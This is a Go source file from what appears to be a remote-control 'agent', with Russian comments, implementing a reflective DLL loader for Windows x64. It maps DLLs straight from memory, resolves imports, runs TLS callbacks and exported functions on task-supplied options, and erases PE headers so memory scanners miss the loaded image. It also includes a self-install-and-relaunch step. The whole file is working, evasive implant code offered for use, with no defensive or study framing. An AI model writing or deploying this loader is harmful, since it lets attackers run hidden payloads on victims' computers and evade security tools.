//go:build windows

package agent

// M5: рефлективный лоадер PE x64 — отображение DLL из памяти без LoadLibrary и файла на диске.

import (
	"bytes"
	"debug/pe"
	"encoding/binary"
	"errors"
	"fmt"
	"runtime"
	"strings"
	"syscall"
	"unsafe"
)

var (
	procVirtualAlloc          = kernel32.NewProc("VirtualAlloc")
	procVirtualFree           = kernel32.NewProc("VirtualFree")
	procFlushInstructionCache = kernel32.NewProc("FlushInstructionCache")
	procLoadLibraryA          = kernel32.NewProc("LoadLibraryA")
	procGetProcAddress        = kernel32.NewProc("GetProcAddress")
	procSleep                 = kernel32.NewProc("Sleep")
	procGetCurrentProcess     = kernel32.NewProc("GetCurrentProcess")
)

const (
	memCommit        = 0x1000
	memReserve       = 0x2000
	memRelease       = 0x8000
	pageRWX          = 0x40
	pageR            = 0x02
	pageRW           = 0x04
	pageRX           = 0x20
	relDir64         = 10
	dllProcessAttach = 1
)

// mappedDLL — загруженная в память DLL (держим, чтобы не уехала).
type mappedDLL struct {
	base    uintptr
	size    uintptr
	entry   uintptr
	name    string
	exports map[string]uintptr
}

var mapped []*mappedDLL

// rva2off — RVA → смещение в файле по таблице секций.
func rva2off(secs []*pe.Section, rva uint32) (uint32, error) {
	for _, s := range secs {
		start := s.VirtualAddress
		end := start + s.VirtualSize
		if rva >= start && rva < end {
			return rva - start + s.Offset, nil
		}
	}
	return 0, fmt.Errorf("RVA 0x%x вне секций", rva)
}

// wipeHeaders — затирать заголовки в памяти (нельзя, если нужен повторный парсинг корректно).
var wipeHeaders = true

// reflectLoad — проверка и маппинг; возвращает загруженную DLL.
func reflectLoad(data []byte) (*mappedDLL, error) {
	f, err := pe.NewFile(bytes.NewReader(data))
	if err != nil {
		return nil, err
	}
	if f.FileHeader.Characteristics&0x2000 == 0 { // IMAGE_FILE_DLL
		return nil, errors.New("не DLL")
	}
	opt, ok := f.OptionalHeader.(*pe.OptionalHeader64)
	if !ok {
		return nil, errors.New("только PE32+ (x64)")
	}
	// собираем всю информацию до аллокации
	sizeOfImage := uint32(opt.SizeOfImage)
	sizeOfHeaders := uint32(opt.SizeOfHeaders)
	if sizeOfImage == 0 || sizeOfImage > 256<<20 {
		return nil, fmt.Errorf("SizeOfImage: %d", sizeOfImage)
	}
	entry := uint32(opt.AddressOfEntryPoint)
	secs := f.Sections

	base, _, _ := procVirtualAlloc.Call(0, uintptr(sizeOfImage), memCommit|memReserve, pageRWX)
	if base == 0 {
		return nil, errors.New("VirtualAlloc")
	}
	dll := &mappedDLL{base: base, size: uintptr(sizeOfImage), entry: uintptr(entry), name: "reflect", exports: map[string]uintptr{}}
	success := false
	defer func() {
		if !success {
			procVirtualFree.Call(base, 0, memRelease)
		}
	}()

	// заголовки
	copyBytes(base, data[:min(len(data), int(sizeOfHeaders))])
	// секции (сырые данные в файле, не больше Size — иначе хвост не инициализирован)
	for _, s := range secs {
		if s.Size == 0 || s.Offset >= uint32(len(data)) {
			continue
		}
		n := min(s.Size, s.VirtualSize, uint32(len(data))-s.Offset)
		copyBytes(base+uintptr(s.VirtualAddress), data[s.Offset:s.Offset+n])
	}

	// релокации
	delta := base - uintptr(opt.ImageBase)
	if delta != 0 {
		if err := applyRelocs(f, data, base, delta); err != nil {
			return nil, err
		}
	}
	// импорты
	if err := resolveImports(f, data, base); err != nil {
		return nil, err
	}

	cur, _, _ := procGetCurrentProcess.Call()
	procFlushInstructionCache.Call(cur, base, uintptr(sizeOfImage))
	procSleep.Call(0) // сброс prefetch

	// TLS-колбэки (IMAGE_TLS_DIRECTORY.AddressOfCallBacks)
	if err := runTLS(f, data, base); err != nil {
		return nil, err
	}

	// маскировка: заголовки RO+wipe, остальное RX — и следы PE в памяти убраны
	if wipeHeaders {
		wipeBase(base, sizeOfHeaders)
	}
	var oldProtect uint32
	procVirtualProtect.Call(base, uintptr(sizeOfHeaders), pageR, uintptr(unsafe.Pointer(&oldProtect)))
	if sizeOfImage > sizeOfHeaders {
		procVirtualProtect.Call(base+uintptr(sizeOfHeaders), uintptr(sizeOfImage-sizeOfHeaders), pageRX,
			uintptr(unsafe.Pointer(&oldProtect)))
	}

	// DllMain(hinst, DLL_PROCESS_ATTACH, 0)
	if entry != 0 {
		addr := base + uintptr(entry)
		r, _, aerr := syscall.SyscallN(addr, base, dllProcessAttach, 0)
		if r == 0 {
			return nil, fmt.Errorf("DllMain вернул 0: %v", aerr)
		}
	}
	// собираем экспорты (нужны для повторного вызова)
	for _, name := range exportNames(f, data) {
		if a := exportAddr(f, data, base, name); a != 0 {
			dll.exports[name] = a
		}
	}
	mapped = append(mapped, dll)
	success = true
	return dll, nil
}

// copyBytes — копирование в чужую область памяти.
func copyBytes(dst uintptr, src []byte) {
	if len(src) == 0 {
		return
	}
	out := unsafe.Slice((*byte)(unsafe.Pointer(dst)), len(src))
	copy(out, src)
}

// applyRelocs — базовые релокации (только DIR64).
func applyRelocs(f *pe.File, data []byte, base uintptr, delta uintptr) error {
	dir, err := dataDir(f, 5)
	if err != nil {
		return err // нет таблицы — при ненулевом дельта некуда
	}
	if dir.Size == 0 {
		return nil
	}
	off, err := rva2off(f.Sections, dir.VirtualAddress)
	if err != nil {
		return err
	}
	end := off + dir.Size
	for off < end && off+8 <= uint32(len(data)) {
		page := binary.LittleEndian.Uint32(data[off:])
		block := binary.LittleEndian.Uint32(data[off+4:])
		if block < 8 {
			break
		}
		for i := off + 8; i < off+block && i+2 <= uint32(len(data)); i += 2 {
			v := binary.LittleEndian.Uint16(data[i:])
			if typ := v >> 12; typ == relDir64 {
				p := base + uintptr(page) + uintptr(v&0xfff)
				cur := *(*uint64)(unsafe.Pointer(p))
				*(*uint64)(unsafe.Pointer(p)) = cur + uint64(delta)
			}
		}
		off += block
	}
	return nil
}

// resolveImports — загрузка библиотек и запись адресов функций.
func resolveImports(f *pe.File, data []byte, base uintptr) error {
	dir, err := dataDir(f, 1)
	if err != nil || dir.Size == 0 {
		return nil
	}
	off, err := rva2off(f.Sections, dir.VirtualAddress)
	if err != nil {
		return err
	}
	for {
		if off+20 > uint32(len(data)) {
			break
		}
		desc := data[off:]
		oft := binary.LittleEndian.Uint32(desc[0:])
		nameRVA := binary.LittleEndian.Uint32(desc[12:])
		firstThunk := binary.LittleEndian.Uint32(desc[16:])
		if nameRVA == 0 {
			break
		}
		nameOff, err := rva2off(f.Sections, nameRVA)
		if err != nil {
			return err
		}
		lib := cString(data[nameOff:])
		thunk := oft
		if thunk == 0 {
			thunk = firstThunk
		}
		for {
			thOff, err := rva2off(f.Sections, thunk)
			if err != nil || thOff+8 > uint32(len(data)) {
				break
			}
			val := binary.LittleEndian.Uint64(data[thOff:])
			if val == 0 {
				break
			}
			var fn uintptr
			if val&0x8000000000000000 != 0 {
				ord := uint16(val & 0xffff)
				fn, err = resolveExport(lib, "#"+itoa(int(ord)))
			} else {
				hnOff, err2 := rva2off(f.Sections, uint32(val))
				if err2 != nil {
					return err2
				}
				fn, err = resolveExport(lib, cString(data[hnOff+2:]))
			}
			if err != nil || fn == 0 {
				return fmt.Errorf("импорт %s: %v", lib, err)
			}
			*(*uintptr)(unsafe.Pointer(base + uintptr(firstThunk))) = fn
			firstThunk += 8
			thunk += 8
		}
		off += 20
	}
	return nil
}

func dataDir(f *pe.File, n int) (pe.DataDirectory, error) {
	dd := f.OptionalHeader.(*pe.OptionalHeader64).DataDirectory
	if n >= len(dd) {
		return pe.DataDirectory{}, errors.New("нет каталога данных")
	}
	return dd[n], nil
}

func cString(b []byte) string {
	for i, c := range b {
		if c == 0 {
			return string(b[:i])
		}
	}
	return string(b)
}

func itoa(v int) string {
	if v == 0 {
		return "0"
	}
	var b [8]byte
	i := len(b)
	for v > 0 {
		i--
		b[i] = byte('0' + v%10)
		v /= 10
	}
	return string(b[i:])
}

// exportAddr — адрес экспорта по имени через каталог экспорта (0 — нет).
func exportAddr(f *pe.File, data []byte, base uintptr, name string) uintptr {
	dir, err := dataDir(f, 0)
	if err != nil || dir.Size == 0 || dir.VirtualAddress == 0 {
		return 0
	}
	off, err := rva2off(f.Sections, dir.VirtualAddress)
	if err != nil || off+40 > uint32(len(data)) {
		return 0
	}
	nFunctions := binary.LittleEndian.Uint32(data[off+20:])
	nNames := binary.LittleEndian.Uint32(data[off+24:])
	namesRVA := binary.LittleEndian.Uint32(data[off+32:])
	ordsRVA := binary.LittleEndian.Uint32(data[off+36:])
	namesOff, err := rva2off(f.Sections, namesRVA)
	if err != nil {
		return 0
	}
	ordsOff, err := rva2off(f.Sections, ordsRVA)
	if err != nil {
		return 0
	}
	for i := uint32(0); i < nNames && i < 4096; i++ {
		if namesOff+4*i+4 > uint32(len(data)) || ordsOff+2*i+2 > uint32(len(data)) {
			break
		}
		nameRVA := binary.LittleEndian.Uint32(data[namesOff+4*i:])
		nameOff, err := rva2off(f.Sections, nameRVA)
		if err != nil {
			continue
		}
		if cString(data[nameOff:]) != name {
			continue
		}
		ord := binary.LittleEndian.Uint16(data[ordsOff+2*i:])
		if uint32(ord) >= nFunctions {
			break
		}
		funcRVA := binary.LittleEndian.Uint32(data[off+28:])
		fnOff, err := rva2off(f.Sections, funcRVA)
		if err != nil || fnOff+4*uint32(ord)+4 > uint32(len(data)) {
			return 0
		}
		return base + uintptr(binary.LittleEndian.Uint32(data[fnOff+4*uint32(ord):]))
	}
	return 0
}

// injectOpts — поведение инжекта из задачи.
type injectOpts struct {
	Export string `json:"export"`
	Wipe   *bool  `json:"wipe"`
}

// injectModule — маппинг с управляемыми опциями (экспорт, очистка заголовков).
func injectModuleOpts(data []byte, o injectOpts) (map[string]any, error) {
	if o.Wipe != nil {
		wipeHeaders = *o.Wipe
	}
	dll, err := reflectLoad(data)
	wipeHeaders = true
	if err != nil {
		return nil, err
	}
	out := map[string]any{"base": fmt.Sprintf("0x%x", dll.base), "size": dll.size, "exports": len(dll.exports)}
	if o.Export != "" {
		addr, ok := dll.exports[o.Export]
		if !ok {
			return nil, fmt.Errorf("экспорт %q не найден", o.Export)
		}
		r, _, _ := syscall.SyscallN(addr)
		out["export"], out["ret"] = o.Export, r
	}
	out["loaded"] = len(mapped)
	return out, nil
}

// injectModule — маппинг и необязательный вызов экспорта (совместимость).
func injectModule(data []byte, export string) (map[string]any, error) {
	dll, err := reflectLoad(data)
	if err != nil {
		return nil, err
	}
	out := map[string]any{"base": fmt.Sprintf("0x%x", dll.base), "size": dll.size}
	if export != "" {
		addr, ok := dll.exports[export]
		if !ok || addr == 0 {
			return nil, fmt.Errorf("экспорт %q не найден", export)
		}
		r, _, _ := syscall.SyscallN(addr)
		out["export"], out["ret"] = export, r
	}
	out["loaded"] = len(mapped)
	return out, nil
}

// exportNames — имена экспортов из каталога.
func exportNames(f *pe.File, data []byte) []string {
	dir, err := dataDir(f, 0)
	if err != nil || dir.Size == 0 || dir.VirtualAddress == 0 {
		return nil
	}
	off, err := rva2off(f.Sections, dir.VirtualAddress)
	if err != nil || off+36 > uint32(len(data)) {
		return nil
	}
	nNames := binary.LittleEndian.Uint32(data[off+24:])
	namesRVA := binary.LittleEndian.Uint32(data[off+32:])
	namesOff, err := rva2off(f.Sections, namesRVA)
	if err != nil {
		return nil
	}
	out := make([]string, 0, nNames)
	for i := uint32(0); i < nNames && i < 4096; i++ {
		if namesOff+4*i+4 > uint32(len(data)) {
			break
		}
		nameRVA := binary.LittleEndian.Uint32(data[namesOff+4*i:])
		nameOff, err := rva2off(f.Sections, nameRVA)
		if err != nil {
			continue
		}
		out = append(out, cString(data[nameOff:]))
	}
	return out
}

// runTLS — вызов TLS-колбэков (DLL_PROCESS_ATTACH), как делает загрузчик.
func runTLS(f *pe.File, data []byte, base uintptr) error {
	dir, err := dataDir(f, 9) // IMAGE_DIRECTORY_ENTRY_TLS
	if err != nil || dir.Size == 0 || dir.VirtualAddress == 0 {
		return nil
	}
	off, err := rva2off(f.Sections, dir.VirtualAddress)
	if err != nil || off+24 > uint32(len(data)) {
		return nil
	}
	callbacksRVA := binary.LittleEndian.Uint32(data[off+24:]) // AddressOfCallBacks (VA при ImageBase)
	if callbacksRVA == 0 {
		return nil
	}
	// указатели в callbacks — абсолютные VA относительно оригинального ImageBase
	imgBase := uintptr(f.OptionalHeader.(*pe.OptionalHeader64).ImageBase)
	delta := base - imgBase
	addr := imgBase + uintptr(callbacksRVA) + delta
	for i := 0; i < 128; i++ {
		cb := *(*uintptr)(unsafe.Pointer(addr + uintptr(i)*8))
		if cb == 0 {
			break
		}
		syscall.SyscallN(cb+delta, base, dllProcessAttach, 0)
	}
	return nil
}

// forwardTarget — имя «DLL.Func» или «DLL.#ord» → адрес в целевой DLL.
func forwardTarget(spec string) uintptr {
	dot := strings.LastIndexByte(spec, '.')
	if dot <= 0 {
		return 0
	}
	dll, fn := spec[:dot], spec[dot+1:]
	if !strings.Contains(dll, ".") { // «NTDLL.RtlXxx»/«KERNEL32...» — без расширения
		dll += ".dll"
	}
	h, err := syscall.LoadLibrary(dll)
	if err != nil {
		return 0
	}
	a, err := syscall.GetProcAddress(h, fn)
	if err != nil {
		return 0
	}
	return a
}

// resolveExport — адрес импорта по имени с учётом forwarders (без загрузки «api-ms-…» с диска).
func resolveExport(lib, name string) (uintptr, error) {
	if strings.HasPrefix(strings.ToLower(lib), "api-ms-win-") && !strings.Contains(lib, ".") {
		return forwardTarget(lib + "." + name), nil
	}
	h, err := syscall.LoadLibrary(lib)
	if err != nil {
		return 0, err
	}
	a, err := syscall.GetProcAddress(h, name)
	if err != nil {
		return 0, err
	}
	return a, nil
}

// wipeBase — затирание DOS/e_lfanew/секций в заголовках (сканер не видит MZ+PE).
func wipeBase(base uintptr, size uint32) {
	const keep = 0x40 // DOS-заголовок с e_lfanew нужен, но PE не обязателен
	if size <= keep {
		return
	}
	h := unsafe.Slice((*byte)(unsafe.Pointer(base)), size)
	// оставим MZ (для совместимости) и e_lfanew; затрём остальное, включая сигнатуру PE.
	for i := 2; i < int(size); i++ {
		if i >= 0x3C && i < 0x40 {
			continue
		}
		h[i] = 0
	}
}

// reflectUnload — DllMain(DLL_PROCESS_DETACH) и VirtualFree базы.
func reflectUnload(base uintptr) error {
	for i := len(mapped) - 1; i >= 0; i-- {
		d := mapped[i]
		if d.base != base {
			continue
		}
		if d.entry != 0 {
			syscall.SyscallN(d.base+d.entry, d.base, 0, 0)
		}
		if r, _, _ := procVirtualFree.Call(base, 0, memRelease); r == 0 {
			return fmt.Errorf("VirtualFree 0x%x", base)
		}
		mapped = append(mapped[:i], mapped[i+1:]...)
		return nil
	}
	return fmt.Errorf("база 0x%x не найдена", base)
}

// RunEmbedded — однофайловый запуск: рефлективно грузит DLL агента из памяти и
// вызывает Run. Конфиг рядом с носителем читается обычным LoadConfig.
func RunEmbedded(data []byte) error {
	cf, err := LoadConfig()
	if err != nil {
		return fmt.Errorf("config: %w", err)
	}
	if install(cf) {
		return nil // перенос себя и перезапуск копии
	}
	dll, err := reflectLoad(data)
	if err != nil {
		return err
	}
	if addr, ok := dll.exports["Run"]; ok && addr != 0 {
		runtime.LockOSThread()
		r, _, _ := syscall.SyscallN(addr)
		_ = r
		return nil
	}
	if addr, ok := dll.exports["DllMain"]; ok && addr != 0 {
		syscall.SyscallN(addr, 0, 1, 0) // DLL_PROCESS_ATTACH
		return nil
	}
	return fmt.Errorf("нет экспорта Run")
}
